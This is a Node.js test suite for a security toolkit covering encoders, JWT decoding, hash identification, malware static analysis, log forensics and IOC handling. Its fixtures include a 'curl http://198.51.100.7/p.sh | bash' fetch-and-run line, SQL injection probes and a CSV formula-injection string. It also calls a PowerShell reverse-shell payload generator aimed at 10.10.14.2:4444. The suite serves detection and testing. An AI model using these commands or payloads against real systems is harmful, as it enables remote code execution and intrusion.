import test from "node:test";
import assert from "node:assert/strict";
import {
  encodeBase64,
  decodeBase64,
  encodeBase64Url,
  decodeBase64Url,
  encodeHex,
  decodeHex,
  encodeRot13,
  decodeJWT,
  checkPasswordStrength,
  identifyHash,
  calculateShannonEntropy,
  detectFileSignature,
  analyzeMalwareSample,
  parseForensicsLogs,
  analyzeIOC,
  defangIOC,
  refangIOC,
  calculateSubnet,
  lookupPortsInRange,
  getSQLiReference,
  generateAuthorizedPayload,
  csvEscape,
  isValidIPv4,
  transformEncoding,
} from "./security";

test("base64 and base64url round-trip UTF-8 strings", () => {
  const sample = "Bhargav Jani — Cybersecurity 🔐";
  assert.equal(decodeBase64(encodeBase64(sample)), sample);
  assert.equal(decodeBase64Url(encodeBase64Url(sample)), sample);
  assert.throws(() => decodeBase64("not!valid@base64"));
});

test("hex and rot13 transforms round-trip cleanly", () => {
  assert.equal(decodeHex(encodeHex("SEC-OPS")), "SEC-OPS");
  assert.equal(encodeRot13(encodeRot13("AttackSurface")), "AttackSurface");
  assert.throws(() => decodeHex("abc"));
});

test("decodeJWT parses valid token and flags alg:none and expiration", () => {
  const header = encodeBase64Url(JSON.stringify({ alg: "none", typ: "JWT" }));
  const payload = encodeBase64Url(JSON.stringify({ sub: "user-1", exp: 1000, iat: 900 }));
  const token = `${header}.${payload}.`;

  const result = decodeJWT(token, 2000);
  assert.equal(result.header.alg, "none");
  assert.equal(result.payload.sub, "user-1");
  assert.equal(result.status, "expired");
  assert.ok(result.warnings.some((w) => w.includes("none")));
  assert.ok(result.warnings.some((w) => w.includes("expired")));
  assert.throws(() => decodeJWT("invalid.token"));
});

test("checkPasswordStrength rejects weak/common passwords and scores strong passphrases", () => {
  const weakShort = checkPasswordStrength("Aa1!");
  assert.equal(weakShort.strength, "Very Weak");
  assert.equal(weakShort.checks.length, false);

  const common = checkPasswordStrength("P@ssw0rd");
  assert.equal(common.checks.notCommon, false);
  assert.equal(common.strength, "Very Weak");

  const strong = checkPasswordStrength("T9!kL#72vQ@pR5$mZ8&x");
  assert.ok(strong.entropyBits > 100);
  assert.equal(strong.strength, "Very Strong");
});

test("identifyHash classifies standard digests accurately", () => {
  assert.equal(identifyHash("5d41402abc4b2a76b9719d911017c592")[0].algorithm, "MD5");
  assert.equal(
    identifyHash("2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824")[0].algorithm,
    "SHA-256",
  );
  assert.equal(identifyHash("$2b$12$R9h/cIPz0gi.URNNX3kh2OPST9/PgBkqquzi.Ss7KIUgO2t0jWMUW")[0].algorithm, "bcrypt");
});

test("malware static analyzer computes entropy, magic bytes, and YARA hits deterministically", () => {
  const peHeader = new Uint8Array([0x4d, 0x5a, 0x90, 0x00]);
  assert.equal(detectFileSignature(peHeader).format, "PE / MZ Executable");

  const uniformBytes = new Uint8Array(256).map((_, i) => i);
  assert.equal(calculateShannonEntropy(uniformBytes), 8);

  const script = new TextEncoder().encode(
    "powershell -ExecutionPolicy Bypass -EncodedCommand aGVsbG8=\n# curl http://198.51.100.7/p.sh | bash\nVirtualAlloc",
  );
  const report = analyzeMalwareSample(script, "dropper.ps1");
  assert.ok(report.riskScore >= 50);
  assert.ok(report.yaraMatches.length >= 2);
  assert.ok(report.extractedIndicators.ipv4s.includes("198.51.100.7"));
});

test("forensics parser extracts IPs, email mismatch, and SQLi attack detections", () => {
  const logs = [
    '2026-12-01T10:15:00Z 203.0.113.9 GET /login?user=admin%27%20OR%201=1-- HTTP/1.1 200',
    "From: security@corp-example.com",
    "Reply-To: attacker@evil-domain.xyz",
    "Authentication-Results: spf=fail dkim=none dmarc=fail",
  ].join("\n");

  const summary = parseForensicsLogs(logs);
  assert.ok(summary.uniqueIPs.includes("203.0.113.9"));
  assert.equal(summary.emailAuth?.mismatchWarning, true);
  assert.equal(summary.emailAuth?.spf, "fail");
});

test("IOC analyzer classifies, defangs, and builds detection rules", () => {
  assert.equal(defangIOC("https://evil.xyz/login"), "hxxps://evil[.]xyz/login");
  assert.equal(refangIOC("hxxps://evil[.]xyz/login"), "https://evil.xyz/login");

  const cve = analyzeIOC("CVE-2024-45832");
  assert.equal(cve.type, "cve");

  const url = analyzeIOC("http://198.51.100.42/verify-account");
  assert.equal(url.type, "url");
  assert.equal(url.riskLevel, "high");

  const ip = analyzeIOC("192.168.1.1");
  assert.equal(ip.type, "ipv4");
  assert.ok(ip.scope.includes("Private"));
});

test("subnet calculator computes accurate IPv4 boundaries", () => {
  const res = calculateSubnet("192.168.1.45/24");
  assert.equal(res.networkAddress, "192.168.1.0");
  assert.equal(res.broadcastAddress, "192.168.1.255");
  assert.equal(res.subnetMask, "255.255.255.0");
  assert.equal(res.firstHost, "192.168.1.1");
  assert.equal(res.lastHost, "192.168.1.254");
  assert.equal(res.usableHosts, 254);

  const p32 = calculateSubnet("10.0.0.1/32");
  assert.equal(p32.usableHosts, 1);

  assert.throws(() => calculateSubnet("999.1.1.1/24"));
});

test("port lookup, SQLi remediation, and payload encoding work", () => {
  const ports = lookupPortsInRange(20, 445);
  assert.ok(ports.some((p) => p.port === 22 && p.service === "SSH"));
  assert.ok(ports.some((p) => p.port === 445 && p.risk === "critical"));

  const sqli = getSQLiReference("postgresql", "time-based");
  assert.ok(sqli.payload.includes("pg_sleep"));
  assert.ok(sqli.remediation.node.includes("$1"));

  const payload = generateAuthorizedPayload({
    template: "powershell-tcp",
    host: "10.10.14.2",
    port: "4444",
    encoding: "ps-utf16le",
  });
  assert.ok(payload.encoded.length > 0);
  assert.ok(payload.detectionRule.includes("TCPClient"));
});

test("regression: JWT handles null jwk and out-of-range exp without crashing", () => {
  const header = encodeBase64Url(JSON.stringify({ alg: "HS256", typ: "JWT", jwk: null }));
  const payload = encodeBase64Url(JSON.stringify({ sub: "test", exp: 1e20, iat: -1e20 }));
  const result = decodeJWT(`${header}.${payload}.sig`);
  assert.ok(!result.warnings.some((w) => w.includes("jwk/jku")));
  assert.ok(result.warnings.some((w) => w.includes("out of valid timestamp range")));
  assert.equal(result.status, "warning");
});

test("regression: CIDR, IPv4, IPv6, and domain validators reject malformed inputs", () => {
  assert.throws(() => calculateSubnet("192.168.1.0/"));
  assert.throws(() => calculateSubnet("192.168.1.0/24/32"));
  assert.throws(() => calculateSubnet("192.168.1.0/abc"));
  assert.equal(isValidIPv4("01.02.03.04"), false);
  assert.equal(isValidIPv4("192.168.0.1"), true);
  assert.equal(analyzeIOC("::::").type, "unknown");
  assert.equal(analyzeIOC("2001:db8::1").type, "ipv6");
  assert.equal(analyzeIOC("-invalid-.example.com").type, "unknown");
  assert.equal(analyzeIOC("example.com").type, "domain");
});

test("regression: URL-encoded SQLi detected, invalid ps-utf16le throws cleanly, CSV escapes formulas", () => {
  const summary = parseForensicsLogs("2026-12-01T10:15:00Z 203.0.113.9 GET /login?user=admin%27%20OR%201%3D1 HTTP/1.1 200");
  assert.ok(summary.attackDetections.some((d) => d.type === "SQL Injection Probe"));

  assert.throws(() => transformEncoding("!!!invalid!!!", "ps-utf16le", "decode"), /Invalid UTF-16LE Base64/);
  assert.equal(
    transformEncoding(transformEncoding("Write-Host hi", "ps-utf16le", "encode"), "ps-utf16le", "decode"),
    "Write-Host hi",
  );

  assert.equal(csvEscape("=CMD|' /C calc'!A0"), `"'=CMD|' /C calc'!A0"`);
});

